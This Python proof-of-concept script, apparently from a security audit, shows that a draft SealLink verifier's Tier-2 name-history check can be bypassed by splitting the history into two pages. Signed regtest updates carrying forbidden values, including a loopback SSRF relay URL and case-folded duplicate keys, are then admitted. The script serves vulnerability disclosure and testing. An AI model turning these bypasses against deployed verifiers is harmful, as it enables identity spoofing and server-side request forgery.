#!/usr/bin/env python3
"""
PoC S4-01: Tier-2 SPV Pagination Bypass of schemas/name-value.schema.json,
SL-IDEN-003 Key Disjointness, Case-Fold Alias Ban, and nostr.relays SSRF Guard,
plus Superseded Case-Fold Alias Tier-1<->Tier-2 Parity Split.

Runs against unmodified v1.0.0-draft.20 (e28f381) with strict Draft 2020-12 JSON
schema validation enabled (enforce_schemas=True, require_jsonschema=True).
"""
from __future__ import annotations

import json
import struct
import sys
from pathlib import Path
from typing import Any

WORKTREE = Path(__file__).resolve().parents[2]
sys.path.insert(0, str(WORKTREE / "tools"))

import seallink_ref as sl
import seallink_verifier as sv


def ecdsa_der(z32: bytes, sk_b: bytes, sighash_byte: int = 0x01) -> bytes:
    d_i = int.from_bytes(sk_b, "big")
    k_i = int.from_bytes(sl.sha256(b"s4-01:" + sk_b + z32), "big") % (sl._N - 1) + 1
    rp_i = sl._point_mul(sl._G, k_i)
    assert rp_i is not None
    rv = rp_i[0] % sl._N
    sv_i = (pow(k_i, sl._N - 2, sl._N) * (int.from_bytes(z32, "big") + rv * d_i)) % sl._N

    def _du(x: int) -> bytes:
        b = x.to_bytes((x.bit_length() + 7) // 8 or 1, "big")
        b = (b"\x00" + b) if (b[0] & 0x80) else b
        return b"\x02" + bytes([len(b)]) + b

    bd_i = _du(rv) + _du(sv_i)
    return b"\x30" + bytes([len(bd_i)]) + bd_i + bytes([sighash_byte])


def raw_tx(ver: int, vins: list[tuple[bytes, int, list[bytes]]], vouts: list[tuple[int, bytes]]) -> bytes:
    has_w = any(w for *_, w in vins)
    out = bytearray(struct.pack("<I", ver))
    if has_w:
        out.extend(b"\x00\x01")
    out.extend(sl._encode_varint(len(vins)))
    for ptx_le, pv, _ in vins:
        out.extend(ptx_le + struct.pack("<I", pv) + b"\x00" + struct.pack("<I", 0xFFFFFFFF))
    out.extend(sl._encode_varint(len(vouts)))
    for vs, sb in vouts:
        out.extend(struct.pack("<Q", vs) + sl._encode_varint(len(sb)) + sb)
    if has_w:
        for *_, wi in vins:
            out.extend(sl._encode_varint(len(wi)))
            for it in wi:
                out.extend(sl._encode_varint(len(it)) + it)
    out.extend(struct.pack("<I", 0))
    return bytes(out)


def mine_rt(prev_hdr_b: bytes, mr_le: bytes, ntime_i: int) -> bytes:
    prev_le = sl.dsha256(prev_hdr_b)
    tgt = sl.bits_to_target(0x207FFFFF)
    for nc in range(100000):
        hb = struct.pack("<I32s32sIII", 0x00010004, prev_le, mr_le, ntime_i, 0x207FFFFF, nc)
        if int.from_bytes(sl.dsha256(hb)[::-1], "big") <= tgt:
            return hb
    raise AssertionError("failed to mine regtest header")


def make_blk_spv(prev_hdr_b: bytes, h_i: int, ntime_i: int, prev_raw: bytes, tx_raw: bytes) -> tuple[bytes, dict[str, Any]]:
    tx_t = sl.parse_raw_tx(tx_raw)
    w_res = b"\x00" * 32
    w_comm = sl.dsha256(sl.dsha256(b"\x00" * 32 + tx_t["wtxid_le"]) + w_res)
    cb_raw = (
        struct.pack("<I", 1)
        + b"\x00\x01\x01"
        + (b"\x00" * 32)
        + struct.pack("<I", 0xFFFFFFFF)
        + b"\x02\x01"
        + bytes([h_i])
        + struct.pack("<I", 0xFFFFFFFF)
        + b"\x01"
        + struct.pack("<Q", 5000)
        + sl._encode_varint(38)
        + (b"\x6a\x24\xaa\x21\xa9\xed" + w_comm)
        + b"\x01\x20"
        + w_res
        + struct.pack("<I", 0)
    )
    cb_t = sl.parse_raw_tx(cb_raw)
    mr_le = sl.dsha256(cb_t["txid_le"] + tx_t["txid_le"])
    hb = mine_rt(prev_hdr_b, mr_le, ntime_i)
    return hb, {
        "block_hash": sl.dsha256(hb)[::-1].hex(),
        "block_header_hex": hb.hex(),
        "block_height": h_i,
        "coinbase_merkle_branch": [tx_t["txid"]],
        "coinbase_tx_hex": cb_raw.hex(),
        "prevout_tx_hex": prev_raw.hex(),
        "tx_hex": tx_raw.hex(),
        "tx_index": 1,
        "txid_branch": [cb_t["txid"]],
        "wtxid_branch": ["00" * 32],
        "wtxid_coinbase_branch": [tx_t["wtxid"]],
    }


def make_empty_blk(prev_hdr_b: bytes, h_i: int, ntime_i: int) -> bytes:
    mr_le = sl.dsha256(b"empty-cb:" + bytes([h_i]))
    return mine_rt(prev_hdr_b, mr_le, ntime_i)


def build_signed_update(prev_tx_raw: bytes, owner_sk: bytes, owner_pk33: str, owner_spk: bytes, name_b: bytes, val_b: bytes) -> bytes:
    prev_t = sl.parse_raw_tx(prev_tx_raw)
    sc = b"\x76\xa9\x14" + sl.hash160(bytes.fromhex(owner_pk33)) + b"\x88\xac"
    upd_spk = sl.encode_name_output("NAME_UPDATE", owner_spk, name=name_b, value=val_b)
    upd_u = sl.parse_raw_tx(raw_tx(0x7100, [(prev_t["txid_le"], 0, [])], [(1000, upd_spk)]))
    z = sl.compute_bip143_sighash(upd_u, 0, sc, 1000, 0x01)
    return raw_tx(0x7100, [(prev_t["txid_le"], 0, [ecdsa_der(z, owner_sk), bytes.fromhex(owner_pk33)])], [(1000, upd_spk)])


def mine_rt_genesis(ntime_i: int) -> bytes:
    mr_le = sl.dsha256(b"s4-01-rt-gen")
    tgt = sl.bits_to_target(0x207FFFFF)
    for nc in range(100000):
        hb = struct.pack("<I32s32sIII", 1, b"\x00" * 32, mr_le, ntime_i, 0x207FFFFF, nc)
        if int.from_bytes(sl.dsha256(hb)[::-1], "big") <= tgt:
            return hb
    raise AssertionError("failed to mine genesis")


def main() -> None:
    rt_gen_hdr = mine_rt_genesis(1296688602)
    rt_genesis = sl.dsha256(rt_gen_hdr)[::-1].hex()

    v_rt = sv.Tier1Verifier(
        pinned_network="regtest",
        pinned_genesis=rt_genesis,
        enforce_schemas=True,
        require_jsonschema=True,
        enabled_modules=sv.ALL_OPTIONAL_MODULES,
    )

    owner_sk = sl.deterministic_privkey("s4-01:owner")
    owner_pk33 = sl.compressed_pubkey(owner_sk)
    owner_xonly = sl.xonly_pubkey(owner_sk)
    owner_pol = {"kind": "key", "pk": owner_pk33}
    owner_spk, _ = sl.compile_script_policy(owner_pol)
    sc = b"\x76\xa9\x14" + sl.hash160(bytes.fromhex(owner_pk33)) + b"\x88\xac"

    other_sk = sl.deterministic_privkey("s4-01:nostr")
    other_xonly = sl.xonly_pubkey(other_sk)

    name_str = "id/t2bypass"
    name_b = name_str.encode("utf-8")
    rand_b = b"\x11" * 20

    # Block 1: self-funded OP_NAME_FIRSTUPDATE with empty value ""
    nn_spk = sl.encode_name_output("NAME_NEW", owner_spk, hash20=sl.hash160(rand_b + name_b))
    nn_raw = raw_tx(0x7100, [(b"\x22" * 32, 0, [])], [(1000, nn_spk)])
    nn_t = sl.parse_raw_tx(nn_raw)

    fu_spk = sl.encode_name_output("NAME_FIRSTUPDATE", owner_spk, name=name_b, rand=rand_b, value=b"")
    fu_u = sl.parse_raw_tx(raw_tx(0x7100, [(nn_t["txid_le"], 0, [])], [(1000, fu_spk)]))
    fu_z = sl.compute_bip143_sighash(fu_u, 0, sc, 1000, 0x01)
    fu_raw = raw_tx(0x7100, [(nn_t["txid_le"], 0, [ecdsa_der(fu_z, owner_sk), bytes.fromhex(owner_pk33)])], [(1000, fu_spk)])
    fu_t = sl.parse_raw_tx(fu_raw)
    h1, u1 = make_blk_spv(rt_gen_hdr, 1, 1296688610, nn_raw, fu_raw)
    reg = {"txid": fu_t["txid"], "vout": 0}

    # Three illegal owner-authored terminal name values (all <= 520B valid Restricted JCS):
    payloads: list[tuple[str, bytes, str]] = [
        (
            "SL-IDEN-003 key reuse (owner_policy key reused as link.release)",
            sl.jcs_encode({"link": {"release": owner_xonly}}),
            "NAME_VALUE_INVALID",
        ),
        (
            "nostr.relays SSRF (private loopback wss://127.0.0.1:8080)",
            sl.jcs_encode({"nostr": {"names": {"_": other_xonly}, "relays": {other_xonly: ["wss://127.0.0.1:8080"]}}}),
            "NAME_VALUE_INVALID",
        ),
        (
            "Case-fold alias LINK + schema-invalid link.notary",
            sl.jcs_encode({"LINK": {"release": "bad"}, "link": {"notary": "not-a-hex-key"}}),
            "WIRE_DUPLICATE",
        ),
    ]

    print("=== PART A: Tier-2 SPV 2-Page Header-Only Terminal Bypass ===")
    for label, evil_val, exp_t1_err in payloads:
        upd_raw = build_signed_update(fu_raw, owner_sk, owner_pk33, owner_spk, name_b, evil_val)
        upd_t = sl.parse_raw_tx(upd_raw)
        h2, u2 = make_blk_spv(h1, 2, 1296688620, fu_raw, upd_raw)
        h3 = make_empty_blk(h2, 3, 1296688630)
        b1_hash = sl.dsha256(h1)[::-1].hex()
        b2_hash = sl.dsha256(h2)[::-1].hex()
        b3_hash = sl.dsha256(h3)[::-1].hex()

        # NEGATIVE CONTROL 1: Single terminal Tier-2 page MUST REFUSE TICKET_PROOF_INVALID
        single_page = {
            "genesis": rt_genesis,
            "has_more": False,
            "headers": [
                {"header_hex": rt_gen_hdr.hex(), "height": 0},
                {"header_hex": h1.hex(), "height": 1},
                {"header_hex": h2.hex(), "height": 2},
                {"header_hex": h3.hex(), "height": 3},
            ],
            "limit": 10,
            "name": name_str,
            "network": "regtest",
            "registration": reg,
            "type": "seallink-tier2-name-history/1",
            "updates": [u1, u2],
        }
        r_single = v_rt.verify_tier2_name_history_page(single_page, owner_pol, current_time=1296688660, require_writer=True)
        assert (r_single.verdict, r_single.refusal_code) == ("REFUSE", "TICKET_PROOF_INVALID"), (label, r_single)

        # NEGATIVE CONTROL 2: Tier-1 resolve_name MUST REFUSE NAME_VALUE_INVALID / WIRE_DUPLICATE
        ch_t1 = sv.ChainView({
            "best_header_height": 3,
            "blocks": {rt_genesis: 0, b1_hash: 1, b2_hash: 2, b3_hash: 3},
            "clock_watermark": 1296688600,
            "comparison_peers": [{"hash_at_tip": b3_hash, "healthy": True, "height": 3, "id": "p1"}],
            "credible_utc_interval": [1296688600, 1296688700],
            "genesis": rt_genesis,
            "in_ibd": False,
            "names": {
                name_str: {
                    "registration": reg,
                    "updates": [
                        {
                            "block_hash": b1_hash,
                            "confirmed_height": 1,
                            "firstupdate_self_funded": True,
                            "op": "NAME_FIRSTUPDATE",
                            "output_script_hex": fu_spk.hex(),
                            "owner_policy": owner_pol,
                            "txid": fu_t["txid"],
                            "vout": 0,
                        },
                        {
                            "block_hash": b2_hash,
                            "confirmed_height": 2,
                            "op": "NAME_UPDATE",
                            "output_script_hex": sl.encode_name_output("NAME_UPDATE", owner_spk, name=name_b, value=evil_val).hex(),
                            "owner_policy": owner_pol,
                            "prev_input": {
                                "sighash_bytes": [1],
                                "txid": fu_t["txid"],
                                "vout": 0,
                                "witness_policy": owner_pol,
                            },
                            "txid": upd_t["txid"],
                            "vout": 0,
                        },
                    ],
                }
            },
            "network": "regtest",
            "node_reachable": True,
            "now": 1296688660,
            "tip_first_sight": 1296688630,
            "tip_hash": b3_hash,
            "tip_header_time": 1296688630,
            "tip_height": 3,
            "txindex": True,
            "txs": {},
        })
        t1_rec, t1_err = v_rt.resolve_name(name_str, ch_t1, expected_owner_policy=owner_pol, expected_registration=reg, require_writer=True)
        assert t1_rec is None and t1_err == exp_t1_err, (label, t1_rec, t1_err)

        # POSITIVE EXPLOIT: Split into schema-valid Page 1 (has_more=True) + Page 2 (has_more=False, updates=[])
        p1_cursor = {
            "entries_seen": 2,
            "height": 2,
            "name": name_str,
            "owner_policy": owner_pol,
            "registration": reg,
            "registration_height": 1,
            "txid": upd_t["txid"],
            "vout": 0,
            "writer_verified": True,
        }
        page1 = {
            "genesis": rt_genesis,
            "has_more": True,
            "headers": [
                {"header_hex": rt_gen_hdr.hex(), "height": 0},
                {"header_hex": h1.hex(), "height": 1},
                {"header_hex": h2.hex(), "height": 2},
            ],
            "limit": 10,
            "name": name_str,
            "network": "regtest",
            "next_cursor": p1_cursor,
            "registration": reg,
            "type": "seallink-tier2-name-history/1",
            "updates": [u1, u2],
        }
        # Strict Draft 2020-12 schema validation check on Page 1
        assert sv.validate_against_schema("schemas/profile-artifact.schema.json#/$defs/Tier2NameHistoryPage", page1, require_jsonschema=True) is None
        r_p1 = v_rt.verify_tier2_name_history_page(page1, owner_pol, current_time=1296688660, require_writer=True)
        assert r_p1.verdict == "ADMIT", (label, r_p1)
        cur1 = r_p1.details["next_cursor"]
        nhc1 = r_p1.details["next_header_checkpoint"]

        page2 = {
            "cursor_height": cur1["height"],
            "cursor_owner_policy": cur1["owner_policy"],
            "cursor_txid": cur1["txid"],
            "cursor_vout": cur1["vout"],
            "genesis": rt_genesis,
            "has_more": False,
            "headers": [
                {"header_hex": h2.hex(), "height": 2},
                {"header_hex": h3.hex(), "height": 3},
            ],
            "limit": 10,
            "name": name_str,
            "network": "regtest",
            "registration": reg,
            "type": "seallink-tier2-name-history/1",
            "updates": [],
        }
        assert sv.validate_against_schema("schemas/profile-artifact.schema.json#/$defs/Tier2NameHistoryPage", page2, require_jsonschema=True) is None
        r_p2 = v_rt.verify_tier2_name_history_page(
            page2,
            owner_pol,
            trusted_checkpoint=nhc1,
            expected_cursor=cur1,
            current_time=1296688660,
            require_writer=True,
        )
        assert r_p2.verdict == "ADMIT" and r_p2.details["writer_verified"] is True, (label, r_p2)
        print(f"  [VERIFIED] {label}:")
        print(f"    NEG_CTRL_1 (Tier-2 1-page): ({r_single.verdict}, {r_single.refusal_code})")
        print(f"    NEG_CTRL_2 (Tier-1 resolve_name): (REFUSE, {t1_err})")
        print(f"    EXPLOIT    (Tier-2 2-page): Page1={r_p1.verdict}, Page2={r_p2.verdict}, writer_verified={r_p2.details['writer_verified']}, accepted_value={r_p1.details['verified_updates'][-1]['value']}")

    print("\n=== PART B: Single-Page Superseded Case-Fold Alias Tier-1<->Tier-2 Split ===")
    cf_val = sl.jcs_encode({"LINK": 1})
    u2_cf_raw = build_signed_update(fu_raw, owner_sk, owner_pk33, owner_spk, name_b, cf_val)
    u2_cf_t = sl.parse_raw_tx(u2_cf_raw)
    h2_cf, u2_cf = make_blk_spv(h1, 2, 1296688620, fu_raw, u2_cf_raw)
    u3_clean_raw = build_signed_update(u2_cf_raw, owner_sk, owner_pk33, owner_spk, name_b, b"")
    u3_clean_t = sl.parse_raw_tx(u3_clean_raw)
    h3_cf, u3_cf = make_blk_spv(h2_cf, 3, 1296688630, u2_cf_raw, u3_clean_raw)
    b1_h = sl.dsha256(h1)[::-1].hex()
    b2_h = sl.dsha256(h2_cf)[::-1].hex()
    b3_h = sl.dsha256(h3_cf)[::-1].hex()

    # Negative Control: Tier-1 resolve_role_policy / _parse_update_value_jcs_only refuses WIRE_DUPLICATE on superseded {"LINK": 1}
    upd_cf_rec = {
        "block_hash": b2_h,
        "confirmed_height": 2,
        "op": "NAME_UPDATE",
        "output_script_hex": sl.encode_name_output("NAME_UPDATE", owner_spk, name=name_b, value=cf_val).hex(),
        "owner_policy": owner_pol,
        "prev_input": {"sighash_bytes": [1], "txid": fu_t["txid"], "vout": 0, "witness_policy": owner_pol},
        "txid": u2_cf_t["txid"],
        "vout": 0,
    }
    t1_sup_v, t1_sup_err = v_rt._parse_update_value_jcs_only(upd_cf_rec, name_str)
    assert t1_sup_v is None and t1_sup_err == "WIRE_DUPLICATE", (t1_sup_v, t1_sup_err)

    # Positive Exploit: Tier-2 single terminal page ADMITs superseded {"LINK": 1}
    t2_cf_page = {
        "genesis": rt_genesis,
        "has_more": False,
        "headers": [
            {"header_hex": rt_gen_hdr.hex(), "height": 0},
            {"header_hex": h1.hex(), "height": 1},
            {"header_hex": h2_cf.hex(), "height": 2},
            {"header_hex": h3_cf.hex(), "height": 3},
        ],
        "limit": 10,
        "name": name_str,
        "network": "regtest",
        "registration": reg,
        "type": "seallink-tier2-name-history/1",
        "updates": [u1, u2_cf, u3_cf],
    }
    r_cf = v_rt.verify_tier2_name_history_page(t2_cf_page, owner_pol, current_time=1296688660, require_writer=True)
    assert r_cf.verdict == "ADMIT", r_cf
    print(f"  [VERIFIED] Superseded {{\"LINK\":1}}: Tier-1 _parse_update_value_jcs_only=REFUSE/{t1_sup_err} vs Tier-2 1-page={r_cf.verdict}")
    print("\nALL S4-01 ASSERTIONS PASSED!")


if __name__ == "__main__":
    main()
